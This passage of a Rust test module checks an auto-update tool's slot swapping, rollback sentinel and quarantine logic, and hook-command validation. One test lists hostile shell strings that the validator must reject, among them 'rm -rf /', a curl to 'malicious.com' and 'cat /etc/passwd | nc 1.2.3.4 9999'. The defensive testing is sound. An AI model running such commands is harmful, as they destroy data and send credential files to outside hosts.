        fs::write(&slot_a_bin, b"#!/bin/sh\necho 'xavier v0.2.20'\n").unwrap();
        #[cfg(unix)]
        fs::set_permissions(&slot_a_bin, fs::Permissions::from_mode(0o755)).unwrap();

        #[cfg(unix)]
        std::os::unix::fs::symlink(&slot_a_bin, slot_mgr.active_binary_path()).unwrap();

        // Now swap into slot_b
        let slot_b_bytes = b"#!/bin/sh\necho 'broken candidate'\n";
        let staged = slot_mgr.stage_binary(slot_b_bytes, None).unwrap();
        slot_mgr.atomic_swap(&staged, BinarySlot::SlotB).unwrap();
        assert_eq!(slot_mgr.detect_active_slot().unwrap(), BinarySlot::SlotB);

        // Arm sentinel probation for slot_b candidate
        let sentinel_config = SentinelConfig {
            state_file: temp_dir.path().join("sentinel.json"),
            health_gate_duration: Duration::from_millis(200),
            poll_interval: Duration::from_millis(50),
            max_consecutive_failures: 3,
            quarantine_duration: Duration::from_secs(3600),
        };
        let sentinel = RollbackSentinel::with_config(sentinel_config);
        sentinel
            .start_probation("broken_sha", "old_good_sha", "slot_b", "slot_a")
            .unwrap();

        // Simulate health probe failing (HTTP 500 or timeout)
        let decision = sentinel
            .supervise_health_gate(&slot_mgr, || async { Ok(false) })
            .await
            .unwrap();

        match decision {
            HealthGateDecision::RolledBack {
                sha, target_slot, ..
            } => {
                assert_eq!(sha, "broken_sha");
                assert_eq!(target_slot, "slot_a");
            }
            other => panic!("Expected RolledBack decision, got {:?}", other),
        }

        // Verify autonomous rollback reverted active pointer back to slot_a!
        assert_eq!(slot_mgr.detect_active_slot().unwrap(), BinarySlot::SlotA);
        let final_state = sentinel.load_state();
        assert_eq!(final_state.status, SentinelStatus::RolledBack);
        assert_eq!(final_state.consecutive_failures, 1);
    }

    #[tokio::test]
    async fn test_sentinel_circuit_breaker_quarantine_tripping() {
        let temp_dir = tempfile::tempdir().unwrap();
        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();

        let sentinel_config = SentinelConfig {
            state_file: temp_dir.path().join("sentinel.json"),
            health_gate_duration: Duration::from_millis(100),
            poll_interval: Duration::from_millis(30),
            max_consecutive_failures: 3,
            quarantine_duration: Duration::from_secs(3600),
        };
        let sentinel = RollbackSentinel::with_config(sentinel_config);

        // Setup dummy backup file for rollback
        fs::write(slot_mgr.backup_binary_path(), b"good binary").unwrap();

        // Simulate 3 consecutive rollbacks
        for i in 1..=3 {
            sentinel
                .start_probation(&format!("fail_sha_{}", i), "old_sha", "slot_b", "slot_a")
                .unwrap();

            let decision = sentinel
                .supervise_health_gate(&slot_mgr, || async { Ok(false) })
                .await
                .unwrap();

            if i < 3 {
                assert!(matches!(decision, HealthGateDecision::RolledBack { .. }));
            } else {
                // On 3rd failure, circuit breaker must trip to Quarantined!
                match decision {
                    HealthGateDecision::Quarantined {
                        consecutive_failures,
                        ..
                    } => {
                        assert_eq!(consecutive_failures, 3);
                    }
                    other => panic!("Expected Quarantined on 3rd failure, got {:?}", other),
                }
            }
        }

        assert!(sentinel.is_quarantined());

        // AutoUpdateService with quarantined sentinel returns quarantined report
        let service = AutoUpdateService::new().with_resilience(slot_mgr, sentinel);
        let report = service.run_startup_check().await.unwrap();
        assert_eq!(report.status, "quarantined");
        assert!(!report.applied);
    }

    #[test]
    fn test_update_hook_metacharacter_rejection() {
        let dangerous_commands = [
            "systemctl restart xavier; rm -rf /",
            "echo update && curl http://malicious.com",
            "echo update || cat /etc/passwd",
            "cat /etc/passwd | nc 1.2.3.4 9999",
            "echo `whoami`",
            "echo $(whoami)",
            "test;ls",
            "test&&ls",
            "test||ls",
            "test|ls",
        ];

        for cmd in dangerous_commands {
            let res = validate_and_tokenize_hook(cmd);
            assert!(
                res.is_err(),
                "Expected rejection of dangerous command: {}",
                cmd
            );
            let pid = execute_update_hook(cmd);
            assert!(
                pid.is_none(),
                "Expected execute_update_hook to return None for: {}",
                cmd
            );
        }
    }

    #[test]
    fn test_update_hook_tokenization_and_quotes() {
        let cmd = r#"systemctl restart "xavier-daemon" --mode 'fast' --dry-run"#;
        let tokens = validate_and_tokenize_hook(cmd).unwrap();
        assert_eq!(
            tokens,
            vec![
                "systemctl",
                "restart",
                "xavier-daemon",
                "--mode",
                "fast",
                "--dry-run"
            ]
        );

        // Test unclosed quotes
        assert!(validate_and_tokenize_hook(r#"echo "unclosed"#).is_err());
        assert!(validate_and_tokenize_hook(r#"echo 'unclosed"#).is_err());

        // Test empty strings
        assert!(validate_and_tokenize_hook("").is_err());
        assert!(validate_and_tokenize_hook("   \t  \n ").is_err());
    }

    #[test]
    fn test_update_hook_safe_execution() {
        #[cfg(unix)]
        {
            let pid = execute_update_hook("true");
            assert!(pid.is_some(), "Expected 'true' to spawn successfully");

            let pid_with_args = execute_update_hook("echo 'Update hook executed successfully'");
            assert!(
                pid_with_args.is_some(),
                "Expected 'echo' with args to spawn successfully"
            );
        }

        // Non-existent binary should gracefully return None
        let pid_missing = execute_update_hook("non_existent_binary_xyz_12345 --flag");
        assert!(pid_missing.is_none());
    }

    #[test]
    fn test_parse_conventional_type_and_scope() {
        let (t, s) = parse_conventional_type_and_scope("feat(ui): responsive configuration panel");
        assert_eq!(t.as_deref(), Some("feat"));
        assert_eq!(s.as_deref(), Some("ui"));

        let (t, s) =
            parse_conventional_type_and_scope("fix(core): thread safety in connection pool");
        assert_eq!(t.as_deref(), Some("fix"));
        assert_eq!(s.as_deref(), Some("core"));

        let (t, s) = parse_conventional_type_and_scope("sec(auth): token rotation mechanism");
        assert_eq!(t.as_deref(), Some("sec"));
        assert_eq!(s.as_deref(), Some("auth"));

        let (t, s) = parse_conventional_type_and_scope("feat: direct feature without scope");
        assert_eq!(t.as_deref(), Some("feat"));
        assert_eq!(s, None);

        let (t, s) =
            parse_conventional_type_and_scope("regular commit message without conventional prefix");
        assert_eq!(t, None);
        assert_eq!(s, None);
    }

    #[test]
    fn test_resolve_doc_links_mappings() {
        // Features / core -> SWAL_VERSIONING.md and docs/
        let feat_links = resolve_doc_links("feat: autonomous sync engine");
        assert!(feat_links.contains(&DOC_LINK_VERSIONING.to_string()));
        assert!(feat_links.contains(&DOC_LINK_MAIN_DOCS.to_string()));

        let core_links = resolve_doc_links("fix(core): connection keepalive");
        assert!(core_links.contains(&DOC_LINK_VERSIONING.to_string()));
        assert!(core_links.contains(&DOC_LINK_MAIN_DOCS.to_string()));

        // UI / frontend -> SRS/REQUIREMENTS.md
        let ui_links = resolve_doc_links("fix(ui): responsive modal dialog");
        assert!(ui_links.contains(&DOC_LINK_SRS_REQUIREMENTS.to_string()));

        let panel_links = resolve_doc_links("feat(panel-ui): dark mode toggle");
        assert!(panel_links.contains(&DOC_LINK_SRS_REQUIREMENTS.to_string()));

        // Security / audit -> ADR-035-trunk-based-ship-show-ask.md
        let sec_links = resolve_doc_links("sec(auth): BIP39 session validation");
        assert!(sec_links.contains(&DOC_LINK_SECURITY_AUDIT.to_string()));

        let audit_links = resolve_doc_links("fix(security): sanitize path traversal");
        assert!(audit_links.contains(&DOC_LINK_SECURITY_AUDIT.to_string()));

        // Vector / memory -> reference/ENV_VARS.md
        let vec_links = resolve_doc_links("perf(vector): sqlite-vec batch indexing");
        assert!(vec_links.contains(&DOC_LINK_VECTOR_MEMORY.to_string()));

        let mem_links = resolve_doc_links("fix(memory): prune expired cache entries");
        assert!(mem_links.contains(&DOC_LINK_VECTOR_MEMORY.to_string()));

        // Default doc link -> docs/
        let default_links = resolve_doc_links("chore: update build dependencies");
        assert_eq!(default_links, vec![DOC_LINK_MAIN_DOCS.to_string()]);
    }

    #[test]
    fn test_format_update_body_includes_bullets_docs_and_commit() {
        let commit = MainCommitInfo {
            sha: "a1b2c3d4e5f67890abcdef1234567890abcdef12".to_string(),
            short_sha: "a1b2c3d".to_string(),
            title: "feat(ui): responsive configuration panel".to_string(),
            improvements: vec![
                "Unified 15 settings into 4 categories".to_string(),
                "Responsive pill bar for smartphones".to_string(),
            ],
            commit_url: "https://github.com/southwest-ai-labs/xavier/commit/a1b2c3d4e5f67890abcdef1234567890abcdef12".to_string(),
            author: "SWAL Team".to_string(),
            date: "2026-11-24T12:00:00Z".to_string(),
        };

        let body = format_update_body("main", &commit);

        // Verify improvement bullets
        assert!(body.contains("Se aplicaron las siguientes mejoras desde main:"));
        assert!(body.contains("• feat(ui): responsive configuration panel"));
        assert!(body.contains("• Unified 15 settings into 4 categories"));
        assert!(body.contains("• Responsive pill bar for smartphones"));

        // Verify technical documentation section & links
        assert!(body.contains("Documentación técnica:"));
        assert!(body.contains(DOC_LINK_SRS_REQUIREMENTS));
        assert!(body.contains(DOC_LINK_VERSIONING));
        assert!(body.contains(DOC_LINK_MAIN_DOCS));

        // Verify direct commit link
        assert!(body.contains("Detalles del commit:"));
        assert!(body.contains("https://github.com/southwest-ai-labs/xavier/commit/a1b2c3d4e5f67890abcdef1234567890abcdef12"));
    }

    #[test]
    fn test_send_desktop_notification_behavior() {
        // Must behave safely whether notify-send is present or absent, without panicking or blocking
        let _ = send_desktop_notification("Xavier Update Test", "Test notification body");

        // Fails safely (returns false) for an invalid / missing binary
        let missing = send_desktop_notification_with_bin(
            "nonexistent_notify_binary_xyz_12345",
            "Xavier Title",
            "Xavier Body",
        );
        assert!(!missing);

        #[cfg(target_os = "linux")]
        {
            // If echo or true is used, succeeds and returns true safely
            let success = send_desktop_notification_with_bin("echo", "Title", "Body");
            assert!(success);
        }
    }
}
